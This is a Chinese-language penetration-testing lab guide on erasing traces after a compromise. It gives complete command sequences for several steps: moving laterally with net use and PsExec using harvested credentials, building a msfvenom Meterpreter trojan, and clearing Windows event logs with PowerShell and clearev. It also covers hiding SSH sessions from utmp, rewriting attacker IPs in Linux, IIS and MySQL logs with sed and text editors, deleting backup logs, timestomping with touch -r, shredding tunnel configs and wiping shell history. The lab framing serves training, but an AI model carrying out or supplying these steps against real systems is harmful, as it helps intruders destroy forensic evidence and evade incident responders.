---
title: "Windows 日志清理"
date: 2026-06-19T09:00:00+08:00
categories: ["渗透测试"]
tags: ["渗透测试", "痕迹清理"]
description: "通过分别使用metasploit和powershell命令清除windows日志内容，了解并掌握windows日志事件的日志文件以及如何清除痕迹。"
images:
  - "/images/og/og-0d680f0b8b.png"
---

## 【实验目的】

（1）通过分别使用metasploit和powershell命令清除windows日志内容，了解并掌握windows日志事件的日志文件以及如何清除痕迹；
（2）通过使用linux基础命令清理痕迹，了解并掌握linux日志等相关文件和命令；
（3）通过分别将Linux web日志和windows web、mysql日志进行替换，了解并掌握Linux web日志和windows web、mysql日志相关配置路径。

## 【知识点】

windows日志、Linux日志、Web日志。

## 【实验原理】

1.Windows日志
Windows操作系统在其运行的生命周期中会记录其大量的日志信息，这些日志信息包括：Windows事件日志（Event Log），Windows服务器系统的IIS日志，FTP日志，Exchange Server邮件服务，MS SQL Server数据库日志等。处理应急事件时，客户提出需要为其提供溯源，这些日志信息在取证和溯源中扮演着重要的角色。

Windows事件日志文件实际上是以特定的数据结构的方式存储内容，其中包括有关系统，安全，应用程序的记录。每个记录事件的数据结构中包含了9个元素（可以理解成数据库中的字段）：日期/时间、事件类型、用户、计算机、事件ID、来源、类别、描述、数据等信息。应急响应工程师可以根据日志取证，了解计算机上上发生的具体行为。

Windows系统中自带了一个叫做事件查看器的工具，它可以用来查看分析所有的Windows系统日志。运行 eventvwr 可以快速打开事件查看器。使用该工具可以看到系统日志被分为了两大类：Windows日志和应用程序和服务日志。

系统内置的三个核心日志文件（System，Security和Application）默认大小均为20480KB（20MB），记录事件数据超过20MB时，默认系统将优先覆盖过期的日志记录。其它应用程序及服务日志默认最大为1024KB，超过最大限制也优先覆盖过期的日志记录。

系统日志包含 Windows 系统组件记录的事件。例如，在启动过程中加载驱动程序或其他系统组件失败将记录在系统日志中。系统组件所记录的事件类型由 Windows 预先确定。默认位置：`%SystemRoot%\System32\Winevt\Logs\System.evtx。`

应用程序日志包含由应用程序或程序记录的事件。例如，数据库程序可在应用程序日志中记录文件错误。程序开发人员决定记录哪些事件。默认位置：`%SystemRoot%\System32\Winevt\Logs\Application.evtx`。

安全日志包含诸如有效和无效的登录尝试等事件，以及与资源使用相关的事件，如创建、打开或删除文件或其他对象。管理员可以指定在安全日志中记录什么事件。例如，如果已启用登录审核，则对系统的登录尝试将记录在安全日志中。默认位置：`%SystemRoot%\System32\Winevt\Logs\Security.evtx`。

2.Linux日志

系统的日志文件一般如下：

/var/log/boot.log，检测和启动硬件、内核功能的信息会记录在里面。只会存储一次。
/var/log/cron，crontab执行的各项信息。
/var/log/dmesg，记录系统在开机的时候内核检测过程所产生的各项信息。
/var/log/lastlog，记录系统上面所有的账号最近一次登入系统时的相关信息。
/var/log/maillog或/var/log/mail/*，记录邮件的往来信息。
/var/log/messages，系统错误信息所在的日志。
/var/log/secure，涉及输入账号密码的过程都会被记录，如su，sudo等。
/var/log/wtmp，/var/log/faillog，这两个文件可以正确记录登入者的账户信息与错误登入时所使用的账户信息。

3.Web日志

MySQL日志是MySQL数据库中记录各种事件和操作的文件（应用程序把工作过程中的事情记录下来保存到文件中，保存下来的东西就是日志）。它包括多种不同类型的日志文件，如二进制日志、错误日志、慢查询日志等。这些日志文件可以用于诊断和解决问题，例如查找错误、分析数据库性能、恢复数据等。

IIS 日志是 Microsoft IIS Web 服务器上发生的事件的记录。这些日志文件提供有关网站、访问网站的用户、IP、错误等的信息。它们是对性能和操作问题进行故障排除的关键证据。

IIS 日志记录是指使 Web 服务器能够生成事件的日志信息并对其进行监视。IIS 日志记录仅特定于 URL 组。启用 IIS 日志记录并查看这些日志文件有助于识别 IIS Web 服务器中的趋势和潜在问题。

IIS 日志记录对于监视 Web 服务器的性能并确保其安全性至关重要。它提供有关用户如何访问您的网站、与您的网页交互以及遇到常见性能问题的信息。定期备份 IIS 服务器日志有助于进行日志取证分析。一个全面的日志管理工具，如管理引擎事件日志分析器帮助 IIS 日志收集，IIS 日志解析,IIS 日志查看、IIS 日志存档等。默认位置：`%systemroot%\system32\logfiles\` 可自由设置。默认日志格式：ex+年份的末两位数字+月份+日期。

Nginx 日志文件是记录 Web 请求和服务器响应的文本文件。在默认情况下，Nginx 服务器会将访问日志记录到 access.log 中，错误日志记录到 error.log 中。access.log 主要用于监控 Web 请求，而 error.log 则用于诊断 Web 服务器的错误和问题。这两个日志文件都非常重要，可以帮助管理员了解 Web 服务器的运行情况，及时发现和处理问题。

## 【软件工具】

- 服务器：Windows Server 2008 1台；防火墙 1台；Windows 10 2台；Windows 2016 1台；
- 交换机/路由：交换机 4台；路由器 1台；
- 软件：metasploit；PsExec；

## 【实验拓扑】

## 【实验预期】

1.Windows系统日志痕迹清除；

2.Linux系统日志痕迹清除；

3.Web日志痕迹清除。

## 【实验步骤】

### 1.Windows系统日志痕迹清除

单击上方菜单栏中的【环境申请】按钮启动实验拓扑，选择拓扑图中左下方的【攻击机2-Windows】，按右键，在弹出的菜单中选择【控制台】，登录【攻击机2-Windows】界面。

双击打开攻击机2-windows桌面【工具】的【frp】文件夹，在该文件夹空白处，右键弹出菜单，选择【在此处打开命令提示符】。

在命令提示符窗口中，输入以下命令，开启本地服务端代理监听7000端口。

```
frps -c frps.ini
```

输入以下命令并按下回车，远程连接目标服务器的SSH202.1.10.57服务器，ssh用户名为【test】，密码为【Com.1234】。如下图所示。

```
ssh test@202.1.10.57
```

输入以下命令并按多次回车，执行frpc客户端与服务端连接。

```
frpc -c /tmp/frpc.ini &
```

双击打开桌面上的远程桌面，下拉【计算机】，选择【202.1.10.34】，单击【连接】按钮，连接目标202.1.10.34服务器。

### (1)通过命令提示符方式进行日志痕迹清除

在桌面右键弹出菜单，选择【在此处打开命令提示符】。

输入以下命令并按回车，使用net use命令使门户网站1【202.1.10.34】与内网域主机【10.0.18.22】之间建立ipc$连接。

```
net use \\10.0.18.22\ipc$ "Xw@A0107." /user:"xiaowang@zhida.com"
```

> 注：创建ipc格式为：【net use \\IP\ipc “密码” /user:“账户名” 】。
> 在第八单元的8.1子任务EarthWorm一级隧道代理得知10.0.18.22内网主机用户名为【xiaowang】，密码为【Xw@A0107.】。

输入【net use】命令并按回车，查看ipc是否建立成功，结果显示已成功建立ipc。

输入以下命令并按回车，利用PsExec.exe远程连接10.0.18.22的ipc$，并成功进入【10.0.18.22】的cmd窗口。

```
PsExec.exe -accepteula \\10.0.18.22 -s cmd.exe
```

> 注：以下为参数解释：
> -accepteula参数=指定是否自动接受Microsoft软件许可条款。
> -s=指定在远程主机上以system账户来运行程序。输入以下并按回车，使用cd命令进入xiaowang账户的AppData目录。

输入以下命令并按回车，查询安全日志事件的前5条事件。

```
wevtutil.exe qe Security /f:text /rd:true /c:5
```

> 注：以下为wevtutil命令参数详解
>
> /f=指定输出应为 XML 格式或文本格式。 如果 <Format> 为 xml，则输出以 xml 格式显示。 如果 <Format> 是文本，则显示不带 XML 标记的输出。 默认值为 Text。
> /rd= 指定读取事件的方向。 <Direction> 可以为 true 或 false。 如果为 true，则首先返回最新的事件。
> /c=设置要读取的最大事件数。

输入以下命令并按回车，查询应用日志事件的前5条事件。

```
wevtutil.exe qe Application /f:text /rd:true /c:5
```

输入以下命令并按回车，查询系统日志事件的前5条事件。

```
wevtutil.exe qe System /f:text /rd:true /c:5
```

输入以下命令并按回车，调用powershell命令清除应用、系统、安全三个日志。

```
PowerShell -Command "& {Clear-Eventlog -Log Application,System,Security}" 
```

输入以下命令并按回车，查询安全日志事件的前5条事件，结果无事件记录。

```
wevtutil.exe qe Security /f:text /rd:true /c:5
```

输入以下命令并按回车，查询应用日志事件的前5条事件，结果剩下一条事件记录。

```
wevtutil.exe qe Application /f:text /rd:true /c:5
```

输入以下命令并按回车，查询系统日志事件的前5条事件，结果剩下一条事件记录。

```
wevtutil.exe qe System /f:text /rd:true /c:5
```

### （2）利用Metasploit工具进行日志痕迹清除

生成木马。在桌面新建命令提示符窗口，输入以下命令并按回车，使用Meatasploit生成正向TCPwindows木马，在桌面生成为shell.exe。

```
msfvenom -p windows/x64/meterpreter/bind_tcp  LPORT=9997 -f exe -a x64 -o shell.exe
```

> 注：-p ：指定使用的payload为windows 64位的正向TCP连接。
>
> LPORT ：指定本机监听端口。
>
> -a :指定为64位的程序
>
> -f 指定为exe，并生成名为shell.exe。

执行木马。将攻击机2-windows桌面上的shell.exe复制粘贴到远程桌面，右键【shell.exe】弹出菜单后选择【以管理员身份运行】。

弹出用户账户控制窗口单击【是】按钮。

使用metasploit工具开启监听。回到Measploit窗口，输入`msfconsole`命令并按下回车键，进入Metasploit控制台界面。

使用use参数选择指定模块，输入以下命令选择指定监听模块并按下回车，进入该模块如下图所示。

```
use exploit/multi/handler
```

输入以下命令并按回车，使用set命令，更改payload为windows/x64/meterpreter/reverse_tcp。

```
set payload windows/x64/meterpreter/bind_tcp
```

输入以下命令并按回车，使用set命令设置目标监听IP。

```
set RHOST 202.1.10.34
```

输入以下命令并按回车，使用set命令设置本机监听端口。

```
set LPORT 9997
```

使用options命令，查看是否已设置正确。

输入run命令后，返回了一个session会话。

利用Meterpreter模块清理日志。输入以下命令并按回车，使用event_manage插件查看当前日志配置列表。

```
run event_manager  –i
```

输入clearev命令并按回车，清除系统日志，可看见清除提示，清除了应用程序日志。

输入以下命令并按回车，再次查看日志内容已清除。

```
run event_manager  –i
```

### 2.Linux系统日志痕迹清除

### （1）隐藏SSH登录日志

单击上方菜单栏中的【环境申请】按钮启动实验拓扑，选择拓扑图中左下方的【攻击机2-Windows】，按右键，在弹出的菜单中选择【控制台】，登录【攻击机2-Windows】界面。在桌面右键弹出菜单，选择【在此处打开命令提示符】。

输入以下命令并按下回车，远程连接目标服务器的SSH 202.1.10.57服务器，ssh用户名为【test】，密码为【Com.1234】。如下图所示。

```
ssh test@202.1.10.57
```

输入w命令按回车，显示用户所使用的tty终端设备为攻击机2-windows设备。

> 注：w命令首先读取系统文件`/var/run/utmp`。

使用exit命令退出，并输入以下命令按回车。

```
ssh -T  test@202.1.10.57 /bin/bash -i
```

再次输入w命令按回车，显示没有任何设备使用的tty终端设备登录。

### （2）替换日志中的IP地址

使用cd命令进入`/var/log`目录。

使用`ls -l`命令并按回车，查看日志文件夹下的日志文件和各类的日志备份文件。

输入以下命令并按回车，查看到安全日志中攻击机的IP。

```
cat secure|grep 67.220.91.68
```

输入以下命令并按回车，替换攻击机的IP【67.220.91.68】为【10.0.18.77】。

```
sed -i 's/67.220.91.68/10.0.18.77/g' secure
```

输入以下命令并按回车，查看到安全日志中替换后【10.0.18.77】日志内容，结果为替换成功为内网地址。

```
cat secure|grep 10.0.18.77
```

### （3）清理备份日志

输入以下命令并按回车，查看到安全备份日志中攻击机的IP。

```
cat secure-20231028|grep 67.220.91.68
```

输入以下命令并按回车，删除boot.log、sercure等日志备份文件。

```
rm -rf boot.log-*
rm -rf secure-*
rm -rf messages-*
rm -rf spooler-*
rm -rf cron-*
rm -rf boot-log-*
rm -rf  btmp-*
rm -rf  maillog-*
```

使用`ls -l`命令可看到日志备份文件已删除。

### （4）清空所有日志

输入以下命令并按回车，使用logrotate清空日志文件。

```
logrotate -f /etc/logrotate.conf
```

> 注：logrotate`是一个用于管理日志文件的工具，它可以自动压缩、轮转和删除日志文件。可以通过编辑`/etc/logrotate.conf`文件来配置`logrotate`。使用`logrotate`命令可以手动执行配置文件中定义的日志文件操作。如系统所示。

输入以下命令并按回车，查看各类日志文件是否清空。

```
cat /var/log/btmp
cat /var/log/lastlog
cat /var/log/wtmp
cat /var/log/utmp
cat /var/log/secure
cat /var/log/message
```

> 注：/var/log/btmp 记录所有登录失败信息，使用lastb命令查看
> /var/log/lastlog 记录所有用户最后一次登录时间的日志，使用lastlog命令查看
> /var/log/wtmp 记录所有用户的登录、注销信息，使用last命令查看
> /var/log/utmp 记录当前已经登录的用户信息，使用w,who,users等命令查看
> /var/log/secure 记录与安全相关的日志信息
> /var/log/message 记录系统启动后的信息和错误日志

### （5）修改文件日期

使用`ls -l`命令可看到相关的日志文件日期已修改最新的时间。

输入以下命令，使用touch命令使各类日志文件变得像`/var/log/gdm`文件日期相同，而gdm文件日期为2020年。

```
touch -r /var/log/gdm /var/log/btmp
touch -r /var/log/gdm /var/log/lastlog
touch -r /var/log/gdm /var/log/wtmp
touch -r /var/log/gdm /var/log/utmp
touch -r /var/log/gdm /var/log/secure
touch -r /var/log/gdm /var/log/message
```

使用`ls -l`命令可看到相关的日志文件日期已修改为2020年。

### （6）擦除文件

输入以下命令并按回车，使用 shred命令安全的从硬盘上frp的配置文件，默认覆盖3次，通过 -n指定数据覆盖次数。

```
shred -f -u -z -v -n 8 /tmp/frpc.ini
shred -f -u -z -v -n 8 /tmp/frps.ini
```

输入以下命令并按回车，使用cat命令分别查看frp配置文件，结果显示文件不存在。

### （7）清空命令历史记录

输入以下命令并按回车，使用head命令查看root目录下的`.bash_history`文件，命令历史记录都保存在此位置。

```
head -n 10 /root/.bash_history
```

输入以下命令并按回车，使用rm命令分别删除root目录下的`.bash_history`文件。

```
rm -rf /root/.bash_history
```

输入以下命令并按回车，清空当前shell的历史记录。

```
history -c
```

### 3.Web日志痕迹清除

单击上方菜单栏中的【环境申请】按钮启动实验拓扑，选择拓扑图中左下方的【攻击机2-Windows】，按右键，在弹出的菜单中选择【控制台】，登录【攻击机2-Windows】界面。在桌面右键弹出菜单，选择【在此处打开命令提示符】。

输入以下命令并按下回车，远程连接目标服务器的SSH202.1.10.57服务器，ssh用户名为【test】，密码为【Com.1234】。如下图所示。

```
ssh -T  test@202.1.10.57 /bin/bash -i
```

### （1）Linux Web日志痕迹清除

分别输入以下命令并按下回车，使用find命令进入access或nginx web服务的日志路径，结果显示该日志路径为`/www/admin/localhost_80/log`。

```
find / -name *access*log
find / -name *nginx*log
```

使用cd命令进入`/www/admin/localhost_80/log`web日志路径。

输入以下命令并按回车，模糊过滤文件名为access和log这个文件，并过滤包含攻击机的IP【67.220.91.68】，输出前5行的内容。

```
cat *access*log|grep 67.220.91.68|head -n 5
```

输入以下命令并按回车，模糊过滤文件名文件包含access和log名称命名的文件，并过滤包含攻击机的IP【67.220.91.30】，输出前5行的内容。

```
cat *access*log|grep 67.220.91.30|head -n 5
```

输入以下命令并按回车，将这所有日志文件包含攻击机的IP【67.220.91.68】和【67.220.91.30】替换为内网IP地址【10.0.18.88】。

```
sed -i 's/67.220.91.68/10.0.18.88/g' *access*log
sed -i 's/67.220.91.30/10.0.18.88/g' *access*log
```

输入以下命令并按回车，再次查看，可以发现内容无法找到攻击机的两个IP地址。

```
cat *access*log|grep 67.220.91.68|head -n 5
cat *access*log|grep 67.220.91.30|head -n 5
```

输入以下命令并按回车，可以看到日志文件已替换成功为内网IP地址【10.0.18.88】。

```
cat *access*log|grep 10.0.18.88|head -n 5
```

使用`ls -l`命令，重新查看当前文件时可发现文件日期已修改为最新的日期。

输入以下命令并按回车，使用touch命令使各类日志文件变得像hacklog文件夹日期相同。

```
touch -r hacklog  *access*log
```

使用`ls -l`命令，重新查看当前文件时可发现文件日期已修改为与hacklog文件夹日期相同。

输入以下命令并按回车，使用rm命令分别删除root目录下的`.bash_history`文件。

```
rm -rf /root/.bash_history
```

输入以下命令并按回车，清空当前shell的历史记录。

```
history -c
```

### （2）Windows Web日志痕迹清除

双击打开桌面上的远程桌面连接，下拉【计算机】，选择【202.1.10.34】，单击【连接】按钮，连接目标202.1.10.34服务器。

进入远程桌面窗口，弹出服务器管理器窗口，依次单击【角色】→【Web 服务器IIS】→【Internet 信息服务】。

单击左侧的【WIN-2008】选项，在【WIN-2008主页】下找到【日志】配置选项。

双击【日志】配置选项，进入【日志】配置窗口，可看到IIS 默认日志路径为`%SystemDrive%\inetpub\logs\LogFiles`，绝对路径为`C:\inetpub\logs\LogFiles`。

进入`C:\inetpub\logs\LogFiles`目录。

> 注：当进入logs文件夹时出现弹窗，单击【继续】按钮即可，若之后的操作出现类似的操作，按此操作即可，
>
> 

进入`C:\inetpub\logs\LogFiles\WSVC1`目录，全选该目录下的所有日志文件，并右键弹出菜单后，选择【打开】，以如下图所示。

弹出记事本窗口，可以看到其中【u_ex231009】和【u_ex231010】这两个文件，可看到攻击机的IP 【67.220.91.68】。

分别在【u_ex231009】和【u_ex231010】这两个文件，按住ctrl+F，弹出替换窗口，在【查找内容】填写【67.220.91.68】，【替换为】填写内网地址【10.0.18.77】，最后单击【全部替换】按钮。

替换IP完成后，最后保存【u_ex231009】和【u_ex231010】这两个文件。

### （3）Windows mysql日志痕迹清除

在桌面右键弹出菜单，选择【在此处打开命令提示符】。

弹出命令提示符窗口，输入以下命令并按回车，使用账号【mysqluser1】，密码【user1mysql】登录本地mysql数据库

```mysql
mysql -umysqluser1 -puser1mysql
```

输入以下命令并按回车，查询通用查询日志的目录默认为MySQL数据目录，mysql通过日志路径为`D:/phpStudy4IIS/Mysql/data/mysql.log`。

```
SHOW VARIABLES LIKE 'general_log%';
```

输入以下命令并按回车，查询查询错误日志的存储路径，`D:/phpStudy4IIS/Mysql/data/WIN-2008.err`如下图所示。

```
SHOW VARIABLES LIKE 'log_err%';
```

进入`D:/phpStudy4IIS/Mysql/data`目录路径，【WIN-2008.err】和【mysql.log】这两个文件分别为通用日志和错误日志。

单击开始菜单按钮输入【notepad++】，并右键【notepad++】图标，弹出菜单选择【以管理员身份运行】。

弹出用户控制窗口，选择【是】按钮。

弹出notepad++窗口。

依次选择菜单栏【File】→【Open】。

弹出窗口，选择文件路径`D:/phpStudy4IIS/Mysql/data`，并按住shift，依次【WIN-2008.err】和【mysql.log】这两个文件，最后单击【打开】按钮。

单击【mysql.log】标签页，找到【mysql.log】文件，可看到攻击机的IP【67.220.91.30】。

按ctrl+H弹出替换窗口，依次填写Find what为攻击机IP【67.220.91.30】，Replace with 填写替换为内网地址IP【10.0.18.77】，最后单击【Replace All】按钮。

替换完成，左上角为红色部分，表示为未保存状态，按住ctrl+s，保存文档。

单击【WIN-2008.err】标签页，找到【WIN-2008.err】文件，可看到攻击机的IP【67.220.91.30】。

按ctrl+H弹出替换窗口，依次填写Find what为攻击机IP【67.220.91.30】，Replace with 填写替换为内网地址IP【10.0.18.77】，最后单击【Replace All】按钮。

替换完成，左上角为红色部分，表示为未保存状态，按住ctrl+s，保存文档。

## 【实验结论】

（1）通过上述操作，分别使用metasploit和powershell命令清除windows日志内容，了解并掌握windows日志事件的日志文件以及如何清除痕迹，符合实验预期；
（2）通过上述操作，使用linux基础命令清理痕迹，了解并掌握linux日志等相关文件和命令，符合实验预期；
（3）通过上述操作，分别将Linux web日志和windows web、mysql日志进行替换，了解并掌握Linux web日志和windows web、mysql日志相关配置路径，符合实验预期。
